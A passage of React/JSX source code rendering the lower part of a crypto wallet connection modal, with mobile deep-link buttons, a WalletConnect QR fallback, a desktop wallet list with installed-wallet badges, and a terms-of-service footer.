                      className="w-full flex items-center justify-between p-4 rounded-xl border border-[#383241] hover:border-[#1fc7d4] hover:bg-[#353547] transition-all group"
                    >
                      <div className="flex items-center gap-4">
                        <div className="w-10 h-10 rounded-lg bg-white flex items-center justify-center p-1.5 shadow-sm">
                          <img src={wallet.icon} alt={wallet.name} className="w-full h-full object-contain" />
                        </div>
                        <div className="text-left">
                          <span className="block text-[#f4eeff] font-bold text-sm group-hover:text-[#1fc7d4]">Open in {wallet.name}</span>
                          <span className="block text-xs text-[#b8add2]">
                            {wallet.type === 'dual' ? 'Solana & EVM' : 'Ethereum & L2s'}
                          </span>
                        </div>
                      </div>
                      <span className="text-[10px] font-bold text-[#b8add2] bg-[#383241] px-2 py-1 rounded-md flex items-center gap-1">
                        <ExternalLink size={10} /> OPEN
                      </span>
                    </button>
                  ))}

                  {/* WalletConnect as secondary fallback */}
                  <div className="pt-2 border-t border-[#383241]">
                    <p className="text-[10px] text-[#666171] font-semibold text-center mb-2">Or connect via QR code</p>
                    <button 
                      onClick={() => handleConnect(WALLET_OPTIONS.find(w => w.id === 'walletConnect'))}
                      disabled={isPending}
                      className="w-full flex items-center justify-between p-3 rounded-xl border border-[#383241] hover:border-[#1fc7d4] hover:bg-[#353547] transition-all group"
                    >
                      <div className="flex items-center gap-4">
                        <div className="w-8 h-8 rounded-lg bg-white flex items-center justify-center p-1 shadow-sm">
                          <img src="https://assets.pancakeswap.finance/web/wallets/walletconnect.png" alt="WalletConnect" className="w-full h-full object-contain" />
                        </div>
                        <span className="text-[#b8add2] font-bold text-xs group-hover:text-[#1fc7d4]">WalletConnect</span>
                      </div>
                    </button>
                  </div>
                </div>
              )}

              {/* DESKTOP: Show all wallet options normally */}
              {!isMobileDevice && (
                <>
                  {WALLET_OPTIONS.map(wallet => {
                    const isInstalled = wallet.checkInstalled();
                    
                    return (
                      <button 
                        key={wallet.id} 
                        onClick={() => handleConnect(wallet)}
                        disabled={isPending}
                        className={`w-full flex items-center justify-between p-4 rounded-xl border border-transparent hover:border-[#1fc7d4] hover:bg-[#353547] transition-all group`}
                      >
                        <div className="flex items-center gap-4">
                          <div className="w-10 h-10 rounded-lg bg-white flex items-center justify-center p-1.5 shadow-sm">
                            <img src={wallet.icon} alt={wallet.name} className="w-full h-full object-contain" />
                          </div>
                          <div className="text-left">
                            <span className="block text-[#f4eeff] font-bold text-sm group-hover:text-[#1fc7d4]">{wallet.name}</span>
                            <span className="block text-xs text-[#b8add2] font-semibold">
                              {wallet.type === 'dual' ? 'Solana & EVM' : (wallet.type === 'evm' ? 'Ethereum & L2s' : 'Solana')}
                            </span>
                          </div>
                        </div>
                        <div className="flex items-center gap-2">
                          {isInstalled && wallet.id !== 'walletConnect' && (
                            <span className="text-[10px] font-bold text-[#31d0aa] bg-[#31d0aa]/10 px-2 py-1 rounded-md">DETECTED</span>
                          )}
                        </div>
                      </button>
                    )
                  })}
                </>
              )}
            </div>
          )}

        </div>
        
        <div className="p-4 border-t border-[#383241] bg-[#27262c]">
          <p className="text-[10px] text-center text-[#666171] font-bold">
            By connecting, you agree to the Protocol Terms of Service.
          </p>
        </div>
      </div>
    </div>
  );
}